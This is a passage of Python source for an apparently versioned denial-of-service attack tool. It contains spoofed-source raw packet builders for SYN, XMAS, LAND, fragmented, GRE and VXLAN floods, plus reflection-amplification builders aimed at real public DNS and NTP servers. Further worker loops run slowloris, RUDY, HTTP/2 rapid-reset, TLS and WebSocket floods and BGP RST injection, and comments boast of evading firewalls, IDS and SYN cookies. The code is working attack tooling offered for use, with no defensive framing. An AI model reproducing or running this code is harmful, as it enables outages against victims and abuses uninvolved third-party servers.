        except OSError: continue
    try: s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
    except: pass
    s.setblocking(False); return s

def _pf_syn(d,p): si=rand_ip();sp=rand_port();seq=random.randint(0,0xFFFFFFFF);t=mk_tcp(si,d,sp,p,seq,0,0x002,b"");return mk_ip(si,d,6,len(t),rand_ttl())+t
def _pf_wsyn(d,p):
    si=rand_ip();sp=rand_port();seq=random.randint(0,0xFFFFFFFF)
    ts=int(time.time())&0xFFFFFFFF
    opts=b'\x02\x04'+struct.pack("!H",1460)+b'\x04\x02'+b'\x08\x0a'+struct.pack("!II",ts,0)+b'\x01'+b'\x03\x03\x08'
    opts+=b'\x00'*((4-len(opts)%4)%4)
    doff=((5+len(opts)//4)<<4); tcp_len=20+len(opts)
    pseudo=struct.pack("!4s4sBBH",socket.inet_aton(si),socket.inet_aton(d),0,6,tcp_len)
    tmp=struct.pack("!HHIIBBHHH",sp,p,seq,0,doff,0x002,65535,0,0)+opts
    chk=cksum(pseudo+tmp); hdr=struct.pack("!HHIIBBHHH",sp,p,seq,0,doff,0x002,65535,chk,0)+opts
    return mk_ip(si,d,6,len(hdr),rand_ttl())+hdr
def _pf_ack(d,p): si=rand_ip();sp=rand_port();seq=random.randint(0,0xFFFFFFFF);an=random.randint(0,0xFFFFFFFF);t=mk_tcp(si,d,sp,p,seq,an,0x010,b"");return mk_ip(si,d,6,len(t),rand_ttl())+t
def _pf_rst(d,p): si=rand_ip();sp=rand_port();seq=random.randint(0,0xFFFFFFFF);t=mk_tcp(si,d,sp,p,seq,0,0x004,b"");return mk_ip(si,d,6,len(t),rand_ttl())+t
def _pf_fin(d,p): si=rand_ip();sp=rand_port();seq=random.randint(0,0xFFFFFFFF);t=mk_tcp(si,d,sp,p,seq,0,0x011,b"");return mk_ip(si,d,6,len(t),rand_ttl())+t
def _pf_xmas(d,p): si=rand_ip();sp=rand_port();seq=random.randint(0,0xFFFFFFFF);t=mk_tcp(si,d,sp,p,seq,0,0x029,b"");return mk_ip(si,d,6,len(t),rand_ttl())+t
def _pf_null(d,p): si=rand_ip();sp=rand_port();t=mk_tcp(si,d,sp,p,0,0,0,b"");return mk_ip(si,d,6,len(t),rand_ttl())+t
def _pf_ecn(d,p): si=rand_ip();sp=rand_port();seq=random.randint(0,0xFFFFFFFF);t=mk_tcp(si,d,sp,p,seq,0,0x0C2,b"");return mk_ip(si,d,6,len(t),rand_ttl())+t
def _pf_urg(d,p): si=rand_ip();sp=rand_port();seq=random.randint(0,0xFFFFFFFF);pl=POOL.rand(32,128);t=mk_tcp(si,d,sp,p,seq,0,0x028,pl);return mk_ip(si,d,6,len(t),rand_ttl())+t
def _pf_mimic(d,p): si=rand_ip();sp=rand_port();seq=random.randint(0,0xFFFFFFFF);h=random.choice(FAKE_HOSTS);pl=b"GET / HTTP/1.1\r\nHost: "+h+b"\r\nUser-Agent: "+random.choice(FAKE_UAS)+b"\r\nAccept: */*\r\n\r\n";t=mk_tcp(si,d,sp,p,seq,0,0x012,pl);return mk_ip(si,d,6,len(t),rand_ttl())+t
def _pf_zerowin(d,p):
    si=rand_ip();sp=rand_port();seq=random.randint(0,0xFFFFFFFF);doff=5<<4;tcp_len=20
    pseudo=struct.pack("!4s4sBBH",socket.inet_aton(si),socket.inet_aton(d),0,6,tcp_len)
    tmp=struct.pack("!HHIIBBHHH",sp,p,seq,0,doff,0x002,0,0,0); chk=cksum(pseudo+tmp)
    hdr=struct.pack("!HHIIBBHHH",sp,p,seq,0,doff,0x002,0,chk,0)
    return mk_ip(si,d,6,len(hdr),rand_ttl())+hdr
def _pf_land(d,p): seq=random.randint(0,0xFFFFFFFF);t=mk_tcp(d,d,p,p,seq,0,0x002,b"");return mk_ip(d,d,6,len(t),rand_ttl())+t
def _pf_mtcp(d,p):
    flags=random.choice([0x002,0x010,0x004,0x011,0x018,0x012,0x020,0x029,0x0C2])
    si=rand_ip();sp=rand_port();seq=random.randint(0,0xFFFFFFFF)
    t=mk_tcp(si,d,sp,p,seq,0,flags,b""); return mk_ip(si,d,6,len(t),rand_ttl())+t
def _pf_udp(d,p,psz=1400): si=rand_ip();sp=rand_port();pl=POOL.get(psz);u=mk_udp(si,d,sp,p,pl);return mk_ip(si,d,17,len(u)+len(pl),rand_ttl())+u+pl
def _pf_udpmax(d,p): si=rand_ip();sp=rand_port();pl=POOL.get(MAX_PAYLOAD);u=mk_udp(si,d,sp,p,pl);return mk_ip(si,d,17,len(u)+len(pl),rand_ttl())+u+pl
def _pf_uswp(d,p): si=rand_ip();sp=rand_port();rdp=rand_port();pl=POOL.rand(32,512);u=mk_udp(si,d,sp,rdp,pl);return mk_ip(si,d,17,len(u)+len(pl),rand_ttl())+u+pl
def _pf_udns(d,p): si=rand_ip();sp=rand_port();pl=POOL.dns_query();u=mk_udp(si,d,sp,53,pl);return mk_ip(si,d,17,len(u)+len(pl),rand_ttl())+u+pl
def _pf_untp(d,p): si=rand_ip();sp=rand_port();pl=POOL.ntp_monlist();u=mk_udp(si,d,sp,123,pl);return mk_ip(si,d,17,len(u)+len(pl),rand_ttl())+u+pl
def _pf_quic(d,p): si=rand_ip();sp=rand_port();pl=POOL.quic_initial();u=mk_udp(si,d,sp,p,pl);return mk_ip(si,d,17,len(u)+len(pl),rand_ttl())+u+pl
def _pf_icmp(d,_=0): si=rand_ip();pl=POOL.rand(32,128);ic=mk_icmp(8,0,pl,random.randint(0,65535),random.randint(0,65535));return mk_ip(si,d,1,len(ic),rand_ttl())+ic
def _pf_icmx(d,_=0): si=rand_ip();pl=POOL.get(65000);ic=mk_icmp(8,0,pl);return mk_ip(si,d,1,len(ic),64)+ic
def _pf_icmr(d,_=0): si=rand_ip();gw=rand_ip();inner=os.urandom(28);payload=socket.inet_aton(gw)+inner;ic=mk_icmp(5,1,payload);return mk_ip(si,d,1,len(ic),rand_ttl())+ic
_DNS_REF=["8.8.8.8","8.8.4.4","1.1.1.1","1.0.0.1","9.9.9.9","149.112.112.112"]
_NTP_REF=["129.6.15.28","132.163.97.1","time.cloudflare.com","time.google.com"]
def _amp_dns(t,r): pl=POOL.dns_query();u=mk_udp(t,r,rand_port(),53,pl);return mk_ip(t,r,17,len(u)+len(pl))+u+pl,r
def _amp_ntp(t,r): pl=POOL.ntp_monlist();u=mk_udp(t,r,rand_port(),123,pl);return mk_ip(t,r,17,len(u)+len(pl))+u+pl,r
def _amp_mc(t,r): pl=POOL.memcached_stats();u=mk_udp(t,r,rand_port(),11211,pl);return mk_ip(t,r,17,len(u)+len(pl))+u+pl,r
def _amp_chg(t,r): pl=POOL.chargen_trigger();u=mk_udp(t,r,rand_port(),19,pl);return mk_ip(t,r,17,len(u)+len(pl))+u+pl,r
def _amp_ssdp(t,r): pl=POOL.ssdp_msearch();u=mk_udp(t,r,rand_port(),1900,pl);return mk_ip(t,r,17,len(u)+len(pl))+u+pl,r
def _amp_snmp(t,r): pl=POOL.snmp_getbulk();u=mk_udp(t,r,rand_port(),161,pl);return mk_ip(t,r,17,len(u)+len(pl))+u+pl,r
def _amp_cldap(t,r): pl=POOL.ldap_searchreq();u=mk_udp(t,r,rand_port(),389,pl);return mk_ip(t,r,17,len(u)+len(pl))+u+pl,r

# ── v15: NEW TCP packet builders ─────────────────────────────────────────────
def _pf_wscale(d,p):
    """SYN + Window Scale TCP option — bypasses WS-aware SYN cookies."""
    si=rand_ip();sp=rand_port();seq=random.randint(0,0xFFFFFFFF)
    # options: MSS(1460) + SACK_PERM + WSCALE(7) + NOP pad
    opts=(b"\x02\x04\x05\xb4"   # MSS=1460
          b"\x04\x02"             # SACK permitted
          b"\x03\x03\x07"        # Window scale = 7 (×128)
          b"\x01")                 # NOP pad
    t=mk_tcp(si,d,sp,p,seq,0,0x002,opts); return mk_ip(si,d,6,len(t),rand_ttl())+t

def _pf_synrst(d,p):
    """SYN+RST combo — confuses stateful tracking in NAT/firewall."""
    si=rand_ip();sp=rand_port();seq=random.randint(0,0xFFFFFFFF)
    t=mk_tcp(si,d,sp,p,seq,0,0x006,b"");return mk_ip(si,d,6,len(t),rand_ttl())+t

def _pf_synfin(d,p):
    """SYN+FIN — confuses IDS/IPS rule engines expecting clean state."""
    si=rand_ip();sp=rand_port();seq=random.randint(0,0xFFFFFFFF)
    t=mk_tcp(si,d,sp,p,seq,0,0x003,b"");return mk_ip(si,d,6,len(t),rand_ttl())+t

def _pf_allflags(d,p):
    """All TCP flags set simultaneously (0x3F) — Christmas tree on steroids."""
    si=rand_ip();sp=rand_port();seq=random.randint(0,0xFFFFFFFF)
    t=mk_tcp(si,d,sp,p,seq,0,0x03F,b"");return mk_ip(si,d,6,len(t),rand_ttl())+t

def _pf_bgprst(d,_p=179):
    """BGP RST injection on port 179 — tears down router peering sessions."""
    si=rand_ip();sp=rand_port();seq=random.randint(0,0xFFFFFFFF)
    t=mk_tcp(si,d,sp,179,seq,random.randint(0,0xFFFFFFFF),0x004,b"")
    return mk_ip(si,d,6,len(t),rand_ttl())+t

# ── v15: NEW UDP packet builders ─────────────────────────────────────────────
def _pf_udnsany(d,p):
    """DNS ANY query flood — higher reflection ratio than standard A query."""
    si=rand_ip();sp=rand_port()
    pl=POOL.dns_any_query(); u=mk_udp(si,d,sp,53,pl)
    return mk_ip(si,d,17,len(u)+len(pl),rand_ttl())+u+pl

def _pf_quicvn(d,p):
    """QUIC Version Negotiation flood — forces version renegotiation loop."""
    si=rand_ip();sp=rand_port()
    pl=POOL.quic_vneg(); u=mk_udp(si,d,sp,p,pl)
    return mk_ip(si,d,17,len(u)+len(pl),rand_ttl())+u+pl

def _pf_udpfrag(d,p):
    """Fragmented UDP — bypasses fragment-unaware ACLs and stateless filters."""
    si=rand_ip();sp=rand_port(); psz=random.randint(1480,8192)
    pl=POOL.rand(psz,psz); chunk=1480
    pkts=[]
    for off in range(0,len(pl),chunk):
        frag=pl[off:off+chunk]; mf=1 if off+chunk<len(pl) else 0
        frag_off_field=(off//8)|(mf<<13)
        # minimal IP header with fragment fields
        ihl=5; ver=4; tos=0; tot=ihl*4+len(frag)
        tid=random.randint(0,65535)
        raw=struct.pack("!BBHHHBBH4s4s",
            (ver<<4)|ihl,tos,tot,tid,frag_off_field,
            rand_ttl(),17,0,
            socket.inet_aton(si),socket.inet_aton(d))
        chk=cksum(raw)
        hdr=struct.pack("!BBHHHBBH4s4s",
            (ver<<4)|ihl,tos,tot,tid,frag_off_field,
            rand_ttl(),17,chk,
            socket.inet_aton(si),socket.inet_aton(d))
        pkts.append(hdr+frag)
    return pkts   # _raw_loop handles list

def _pf_gre(d,p):
    """GRE-encapsulated flood (proto 47) — bypasses L4 ACLs entirely."""
    si=rand_ip();sp=rand_port();inner_ip=rand_ip()
    # inner TCP SYN inside GRE
    inner_t=mk_tcp(inner_ip,d,sp,p,random.randint(0,0xFFFFFFFF),0,0x002,b"")
    inner=mk_ip(inner_ip,d,6,len(inner_t),64)+inner_t
    gre_hdr=struct.pack("!HH",0x0000,0x0800)   # flags=0, proto=IPv4
    outer=mk_ip(si,d,47,len(gre_hdr)+len(inner),rand_ttl())
    return outer+gre_hdr+inner

def _pf_vxlan(d,p):
    """VXLAN-encapsulated flood (UDP 4789) — bypasses overlay-unaware defenses."""
    si=rand_ip();sp=rand_port()
    vni=random.randint(0,0xFFFFFF)
    vxlan_hdr=struct.pack("!II",0x08000000,vni<<8)   # flags=0x08, VNI
    # inner Ethernet+IP payload
    inner=os.urandom(random.randint(64,256))
    pl=vxlan_hdr+inner
    u=mk_udp(si,d,sp,4789,pl)
    return mk_ip(si,d,17,len(u)+len(pl),rand_ttl())+u+pl

# ── v15: NEW ICMP packet builders ────────────────────────────────────────────
def _pf_icmte(d,_=0):
    """ICMP Time Exceeded (type 11) — TTL manipulation flood."""
    si=rand_ip(); inner=os.urandom(28)   # fake inner IP header + first 8 bytes
    payload=inner; ic=mk_icmp(11,0,payload)
    return mk_ip(si,d,1,len(ic),rand_ttl())+ic

def _pf_icmun(d,_=0):
    """ICMP Destination Unreachable (type 3) — unreachable flood."""
    si=rand_ip(); inner=os.urandom(28)
    ic=mk_icmp(3,random.choice([0,1,2,3,10]),inner)
    return mk_ip(si,d,1,len(ic),rand_ttl())+ic

# ── v15: NEW AMP reflector lists ─────────────────────────────────────────────
_RDP_REF  =["64.4.6.100","13.107.6.152","52.114.0.0","20.42.4.0","23.100.0.1",
             "52.239.168.0","20.60.0.1","13.69.9.10","51.144.0.1","40.90.0.1"]
_PLEX_REF =["54.84.248.44","18.188.0.1","52.52.0.1","35.160.0.1","52.74.0.1",
             "13.56.0.1","54.193.0.1","13.58.0.1","18.144.0.1","52.38.0.1"]
_COAP_REF =["5.9.74.168","37.97.187.60","192.168.1.1","10.0.0.1","172.16.0.1",
             "185.220.101.1","77.111.240.1","93.184.216.34","151.101.1.1","1.2.3.4"]
_MDNS_REF =["224.0.0.251"]   # mDNS is multicast — single dest
_WSD_REF  =["239.255.255.250"]  # WS-Discovery multicast
_NFS_REF  =["8.8.8.8","1.1.1.1","9.9.9.9","208.67.222.222","76.76.19.19",
             "185.228.168.9","76.223.122.150","94.140.14.14","64.6.64.6","156.154.70.1"]

def _amp_rdp(t,r): pl=POOL.rdp_probe();u=mk_udp(t,r,rand_port(),3389,pl);return mk_ip(t,r,17,len(u)+len(pl))+u+pl,r
def _amp_plex(t,r): pl=POOL.plex_probe();u=mk_udp(t,r,rand_port(),32414,pl);return mk_ip(t,r,17,len(u)+len(pl))+u+pl,r
def _amp_coap(t,r): pl=POOL.coap_discover();u=mk_udp(t,r,rand_port(),5683,pl);return mk_ip(t,r,17,len(u)+len(pl))+u+pl,r
def _amp_mdns(t,r): pl=POOL.mdns_query();u=mk_udp(t,r,rand_port(),5353,pl);return mk_ip(t,r,17,len(u)+len(pl))+u+pl,"224.0.0.251"
def _amp_wsd(t,r): pl=POOL.wsd_probe();u=mk_udp(t,r,rand_port(),3702,pl);return mk_ip(t,r,17,len(u)+len(pl))+u+pl,"239.255.255.250"
def _amp_nfs(t,r): pl=POOL.nfs_probe();u=mk_udp(t,r,rand_port(),111,pl);return mk_ip(t,r,17,len(u)+len(pl))+u+pl,r
def _amp_dnsany(t,r): pl=POOL.dns_any_query();u=mk_udp(t,r,rand_port(),53,pl);return mk_ip(t,r,17,len(u)+len(pl))+u+pl,r

# ══════════════════════════════════════════════════════════════════════════════
#  WORKER LOOPS  (unchanged from v10)
# ══════════════════════════════════════════════════════════════════════════════
def _raw_loop(build_fn,dst_ip,dp,stop,rate=0):
    try: sock=_hraw_sock()
    except PermissionError: _inc(d=1); return
    n=0
    try:
        while not stop.is_set():
            try:
                pkt=build_fn(dst_ip,dp)
                pkts=pkt if isinstance(pkt,list) else [pkt]
                for p in pkts:
                    try: sock.sendto(p,(dst_ip,0)); _inc(s=1,b=len(p))
                    except BlockingIOError: time.sleep(0.0001)
                    except OSError: _inc(d=1)
            except Exception: _inc(d=1)
            n+=1
            if n>=512: _flush(); n=0
    finally:
        _flush()
        try: sock.close()
        except: pass

def _amp_loop(build_fn,dst_ip,reflectors,stop,rate=0):
    try: sock=_hraw_sock()
    except PermissionError: _inc(d=1); return
    n=0
    try:
        while not stop.is_set():
            srv=random.choice(reflectors)
            try:
                result=build_fn(dst_ip,srv); pkt,refl=result
                sock.sendto(pkt,(refl,0)); _inc(s=1,b=len(pkt))
            except(BlockingIOError,OSError): _inc(d=1)
            except Exception: _inc(d=1)
            n+=1
            if n>=512: _flush(); n=0
    finally:
        _flush()
        try: sock.close()
        except: pass

def _udp_direct_loop(dst_ip,dp,psz,stop,rate=0):
    pool=[os.urandom(psz) for _ in range(256)]
    socks=[_hudp_sock() for _ in range(4)]
    dst=(dst_ip,dp); idx=0; sidx=0; n=0
    try:
        while not stop.is_set():
            try: socks[sidx].sendto(pool[idx],dst); _inc(s=1,b=psz)
            except BlockingIOError: pass
            except OSError: _inc(d=1)
            idx=(idx+1)%256; sidx=(sidx+1)%4; n+=1
            if n>=BURST_FLUSH:
                _flush(); n=0
    finally:
        _flush()
        for s in socks:
            try: s.close()
            except: pass

def _tcp_flood_loop(dst_ip,dp,psz,use_http,stop,burst=32):
    if use_http:
        pool=[]; paths=[b"/",b"/index.php",b"/admin",b"/api/v1",b"/graphql",b"/.env"]
        for _ in range(200):
            ua=random.choice(FAKE_UAS); path=random.choice(paths); host=random.choice(FAKE_HOSTS)
            if random.random()<0.4:
                body=os.urandom(random.randint(16,min(psz,4096)))
                req=(b"POST "+path+b" HTTP/1.1\r\nHost: "+host+b"\r\nUser-Agent: "+ua+
                     b"\r\nContent-Length: "+str(len(body)).encode()+b"\r\nContent-Type: application/json\r\n\r\n"+body)
            else:
                req=(b"GET "+path+b"?"+os.urandom(8).hex().encode()+b" HTTP/1.1\r\nHost: "+host+
                     b"\r\nUser-Agent: "+ua+b"\r\nAccept: */*\r\nCache-Control: no-cache\r\nConnection: keep-alive\r\n\r\n")
            pool.append(req)
    else:
        pool=[os.urandom(psz) for _ in range(200)]
    idx=0; n=0
    while not stop.is_set():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
            s.setsockopt(socket.SOL_SOCKET,socket.SO_SNDBUF,8*1024*1024)
            s.settimeout(0.5); t0=time.monotonic(); s.connect((dst_ip,dp))
            lat_us=int((time.monotonic()-t0)*1_000_000)
            for _ in range(burst):
                if stop.is_set(): break
                s.sendall(pool[idx]); _inc(s=1,b=len(pool[idx]),lat_us=lat_us); lat_us=0
                idx=(idx+1)%len(pool)
            n+=1
            if n>=512: _flush(); n=0
        except OSError: _inc(d=1)
        finally:
            try: s.close()
            except: pass
    _flush()

def _slowloris_loop(dst_ip,dp,stop,max_socks=250):
    socks=[]
    def _open():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.settimeout(4.0)
            t0=time.monotonic(); s.connect((dst_ip,dp)); lat_us=int((time.monotonic()-t0)*1_000_000)
            ua=random.choice(FAKE_UAS); host=random.choice(FAKE_HOSTS)
            partial=(b"GET /?"+os.urandom(6).hex().encode()+b" HTTP/1.1\r\nHost: "+host+
                     b"\r\nUser-Agent: "+ua+b"\r\nAccept: */*\r\nX-Custom: "+os.urandom(4).hex().encode())
            s.sendall(partial); _inc(s=1,b=len(partial),lat_us=lat_us); return s
        except OSError: _inc(d=1); return None
    n=0
    while not stop.is_set():
        while len(socks)<max_socks and not stop.is_set():
            s=_open()
            if s: socks.append(s)
        dead=[]
        for i,s in enumerate(socks):
            if stop.is_set(): break
            try:
                hdr=b"X-k-"+os.urandom(2).hex().encode()+b": "+os.urandom(4).hex().encode()+b"\r\n"
                s.sendall(hdr); _inc(b=len(hdr))
            except OSError: dead.append(i)
        for i in reversed(dead):
            try: socks[i].close()
            except: pass
            socks.pop(i)
        n+=1
        if n>=32: _flush(); n=0
        stop.wait(10.0)
    for s in socks:
        try: s.close()
        except: pass
    _flush()

def _tls_loop(dst_ip,dp,stop):
    ctx=ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    try: ctx.set_ciphers("ALL:@SECLEVEL=0")
    except ssl.SSLError: pass
    fake_hosts=[h.decode() for h in FAKE_HOSTS]+["cdn."+os.urandom(4).hex()+".com"]
    n=0
    while not stop.is_set():
        sni=random.choice(fake_hosts); ua=random.choice(FAKE_UAS)
        req=(b"GET / HTTP/1.1\r\nHost: "+sni.encode()+b"\r\nUser-Agent: "+ua+b"\r\nAccept: */*\r\nConnection: close\r\n\r\n")
        raw=None
        try:
            raw=socket.socket(socket.AF_INET,socket.SOCK_STREAM); raw.settimeout(3.0)
            t0=time.monotonic(); raw.connect((dst_ip,dp)); tls=ctx.wrap_socket(raw,server_hostname=sni)
            lat_us=int((time.monotonic()-t0)*1_000_000); tls.sendall(req); _inc(s=1,b=len(req),lat_us=lat_us)
        except OSError: _inc(d=1)
        finally:
            if raw:
                try: raw.close()
                except: pass
        n+=1
        if n>=512: _flush(); n=0
    _flush()

def _http2_loop(dst_ip,dp,stop):
    _H2_PREFACE=b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"
    def h2f(ft,flags,sid,payload):
        ln=len(payload); hdr=struct.pack("!I",(ln<<8)|ft)[1:]+struct.pack("!BI",flags,sid&0x7FFFFFFF)
        return hdr+payload
    def settings():
        p=struct.pack("!HI",0x1,4096)+struct.pack("!HI",0x3,0xFFFF)+struct.pack("!HI",0x4,0xFFFFFF)
        return h2f(0x4,0,0,p)
    def winupd(sid,inc): return h2f(0x8,0,sid,struct.pack("!I",inc&0x7FFFFFFF))
    def hdrs(sid,host):
        def lit(n,v): return b'\x00'+bytes([len(n)])+n+bytes([len(v)])+v
        hpack=(b'\x82\x87\x84'+lit(b':authority',host.encode())+lit(b'user-agent',random.choice(FAKE_UAS))+lit(b'cache-control',b'no-cache'))
        return h2f(0x1,0x4,sid,hpack)
    def rst(sid): return h2f(0x3,0,sid,struct.pack("!I",0x8))
    def ping():   return h2f(0x6,0,0,os.urandom(8))
    ctx=ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    try: ctx.set_alpn_protocols(["h2","http/1.1"])
    except: pass
    host=random.choice(FAKE_HOSTS).decode(); n=0
    while not stop.is_set():
        raw=None
        try:
            raw=socket.create_connection((dst_ip,dp),timeout=3.0)
            sock=ctx.wrap_socket(raw,server_hostname=host); sock.settimeout(3.0)
            sock.sendall(_H2_PREFACE+settings()+winupd(0,0x7FFFFFFF)); sid=1
            for _ in range(200):
                if stop.is_set(): break
                sock.sendall(hdrs(sid,host)+rst(sid)); _inc(s=1,b=50); sid+=2
                if sid>0x7FFFFFF0: sid=1
            for _ in range(50):
                if stop.is_set(): break
                sock.sendall(ping()); _inc(s=1,b=17)
            n+=1
            if n>=64: _flush(); n=0
        except Exception: _inc(d=1)
        finally:
            if raw:
                try: raw.close()
                except: pass
    _flush()

def _ws_loop(dst_ip,dp,stop,max_socks=200):
    socks=[]; host=random.choice(FAKE_HOSTS).decode()
    def _open():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.settimeout(3.0)
            s.connect((dst_ip,dp)); s.sendall(POOL.ws_handshake(host))
            socks.append(s); _inc(s=1,b=200)
        except Exception: _inc(d=1)
    for _ in range(max_socks):
        if stop.is_set(): break
        _open()
    n=0
    while not stop.is_set():
        dead=[]
        for s in socks:
            try:
                pl=os.urandom(random.randint(4,32)); mask=os.urandom(4)
                masked=bytes(pl[i]^mask[i%4] for i in range(len(pl)))
                frame=bytes([0x81,0x80|len(pl)])+mask+masked
                s.sendall(frame); _inc(s=1,b=len(frame))
            except Exception: dead.append(s)
        for s in dead:
            socks.remove(s)
            try: s.close()
            except: pass
            if not stop.is_set(): _open()
        n+=1
        if n>=32: _flush(); n=0
        time.sleep(0.5)
    for s in socks:
        try: s.close()
        except: pass
    _flush()

def _rudy_loop(dst_ip,dp,stop,max_socks=150):
    socks=[]; host=random.choice(FAKE_HOSTS)
    def _open():
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.settimeout(3.0)
            s.connect((dst_ip,dp))
            s.send(b"POST / HTTP/1.1\r\nHost: "+host+b"\r\nUser-Agent: "+random.choice(FAKE_UAS)+
                   b"\r\nContent-Length: 10000000\r\nContent-Type: application/x-www-form-urlencoded\r\nConnection: keep-alive\r\n\r\n")
            socks.append(s); _inc(s=1,b=250)
        except Exception: _inc(d=1)
    for _ in range(max_socks):
        if stop.is_set(): break
        _open()
    n=0
    while not stop.is_set():
        dead=[]
        for s in socks:
            try: s.send(b'A'); _inc(b=1)
            except Exception: dead.append(s)
        for s in dead:
            socks.remove(s)
            try: s.close()
            except: pass
            if not stop.is_set(): _open()
        n+=1
        if n>=32: _flush(); n=0
        time.sleep(1.0)
    for s in socks:
        try: s.close()
        except: pass
    _flush()

# MC workers
_MC_PROTOS=[47,107,110,210,315,335,340,393,404,477,498,573,578,
            735,754,755,756,757,758,759,760,761,762,763,764,765,766,767,768,769]
_MC_NAMES=[
    # ── Streamers / known players (original 180) ──────────────────────────────
    "Notch","jeb_","Dinnerbone","herobrine","xXDragonSlayer","CraftMaster","SteveMcPlay","NightHunter",
    "Alex","Steve","Dream","TommyInnit","Technoblade","GeorgeNotFound","Sapnap","BadBoyHalo",
    "Skeppy","Ph1LzA","WilburSoot","Ranboo","Tubbo","Quackity","Karl","Fundy","Eret","HBomb",
    "Punz","Purpled","Awesamdude","Ponk","Antfrost","Nihachu","Callahan","ConnorEatsPants",
    "Foolish","Slimecicle","Michaelmcchill","Hannahxxrose","Velvet","Jack","CaptainPuffy",
    "Vikkstar","Preston","Stampylonghead","iBallisticSquid","L4brant","BajanCanadian",
    "Lachlan","TheCampingRusher","JeromeASF","MrCrainer","SSundee","FuturisticHub",
    "Bodil40","Grapeapplesauce","Vikkstar123","Woofless","xBayani",
    "CreeperFarts","DiamondMinecart","GizzyGazza","HuskMiner","ItzBlitz","JackFrost",
    "KidPanda","LittleLizardGaming","MrTLexify","NoochM","OrkHD","PeetahBread",
    "QuentinFTW","RageElixir","SkyDoesMinecraft","TBNRFrags","UnspeakableGaming",
    "VoosGaming","WilburPig","Xisuma","YamiNoGames","ZerkaaHD","AciDic_BliTzz",
    "BeckBroJack","CraftedRL","DanTDM","EthanGamer","FeralBerzerker","GoodTimesWithScar",
    "HermitCraft","ImpulseSV","JoeHills","KingdomKraft","LDShadowLady","Mumbo","NeoMc",
    "OriginalGaming","Pixlriffs","QuietJ","Rendog","Stress","Tango","UltravioletUser",
    "Vintage_Beef","Welsknight","XBCrafted","ZombieGoBoom","CubFan","Docm77","Etho",
    "FalseSymmetry","Grian","HypnoTizd","iJevin","Jessassin","Keralis","Lionmaker",
    "MindCrack","Nebris","Oleader","PauseUnpause","ReNDoG","Sethbling","TFC","UHC_hero",
    "VintageGuru","W92Baj","Xephos","YogsHannah","Zoey","Arsenic","BlizzyMC","Crundee",
    "DeNiZeN","ElybeatmakerMC","FlameHaze","GoldRogerMC","HoloMC","IronFistMC","JadeMC",
    "KryptonMC","LuciferMC","MythrilMC","NebulaMC","OnyxMC","PhantomMC","QuartzMC",
    "RadiantMC","SapphireMC","TitaniumMC","UraniumMC","VoidwalkerMC","WillowMC",
    "XenonMC","YggdrasilMC","ZephyrMC","AetherMC","BorealMC","CrimsonMC","DawnMC",
    "EclipseMC","FrostbiteMC","GlacierMC","HorizonMC","InfernoMC","JungleMC",
    "KrakenMC","LavaMC","MistMC","NovaRift","ObsidianMC","PineMC","QuantumMC",
    "RavineMC","StormMC","ThunderMC","UltraMC","VolcanicMC","WarpMC","XtraMC","ZenithMC",
    # ── Extended pool (+220 — total 400) ─────────────────────────────────────
    "CreeperKing","DiamondHunter","EndermanSlayer","FurnaceSmith","GhastBuster",
    "HuskRider","IronGolemFan","JungleExplorer","KnightOfEnd","LavaWalker",
    "MesaRider","NetherGuard","OceanDiver","PortalJumper","QuartzMiner",
    "RedstoneWiz","SlimeFarmer","TridenThrower","UnderwaterBase","VillagerTrade",
    "WitchHunter","XpFarmer","YeetCraft","ZombieFighter","AbyssalCraft",
    "BlazeRunner","CauldronBrew","DungeonDelver","EnchantMaster","ForgeKing",
    "GravityBreaker","HerobrineHunt","IceShard","JerkyJumper","KelpFarmer",
    "LootGoblin","MobGrinder","NightCrawler","OutpostRaider","PiglinTrader",
    "QuickBuild","RavineRunner","SpawnKiller","TerracottaKing","UltimateBuilder",
    "VaultBreaker","WanderingMob","XPCollector","YellowBeard","ZeroGravity",
    "AncientDebris","BasaltDelta","CrimsonForest","DriedKelp","EmptyVoid",
    "FungalBase","GoldFarm","HoglinRanch","IgneousPath","JungleShrине",
    "KelpForest","LavaFalls","MagmaBlock","NetherBrick","ObsidianTower",
    "PrismarineHall","QuartzPillar","RedstoneTrap","SoulSand","TwistingVine",
    "UnderworldKing","VineWatcher","WarpedStem","XPDrop","YellowBand",
    "ZombifiedPig","AnchorDrop","BlazePowder","CoralFan","DragonEgg",
    "ElytraFlier","FireworkLaunch","GoldenAxe","HorseTamer","IcySpike",
    "JungleLog","KnowledgeBook","LanternLight","MushroomIsle","NetherStar",
    "OakForestKing","PhantomMemb","QuicksilverX","RabbitHide","SaddleUp",
    "TurtleShell","UnicodeBlock","VexSummoner","WerewolfMC","XplosiveBow",
    "YarnBall","ZombieHead","AlphaSteve","BetaAlex","GammaNotch",
    "DeltaDream","EpsilonTech","ZetaGeorge","EtaHBomb","ThetaPunz",
    "IotaRenboo","KappaTubbo","LambdaFundy","MuEret","NuCallahan",
    "XiPonk","OmicronFoolish","PiSlime","RhoMichaelmc","SigmaVelvet",
    "TauCaptain","UpsilonVikk","PhiPreston","ChiStampy","PsiIBall",
    "OmegaLachlan","AlphaRusher","BetaJerome","GammaCrainer","DeltaSSundee",
    "EpsilonBodil","ZetaGrape","EtaWoofless","ThetaBayani","IotaCreepr",
    "KappaDiamond","LambdaGizzy","MuHusk","NuItzBlitz","XiJackFrost",
    "OmicronKid","PiLizard","RhoTLexify","SigmaNooch","TauOrk",
    "UpsilonPeet","PhiQuentin","ChiRage","PsiSkyDoes","OmegaTBNR",
    "AlphaUnspeakable","BetaVoos","GammaWilbur","DeltaXisuma","EpsilonYami",
    "ZetaZerkaa","EtaAcidic","ThetaBeck","IotaCrafted","KappaDan",
    "LambdaEthan","MuFeral","NuGoodTime","XiHermit","OmicronImpulse",
    "PiJoeHills","RhoKingdom","SigmaLDShadow","TauMumbo","UpsilonNeo",
    "PhiOriginal","ChiPixlriffs","PsiQuietJ","OmegaRendog","ShadowCraft",
    "NeonBuild","CyberMine","GhostBlock","PixelArcher","RuneSmith",
    "VoidHunter","StarForger","MoonWatcher","SolarFlare","CometRider",
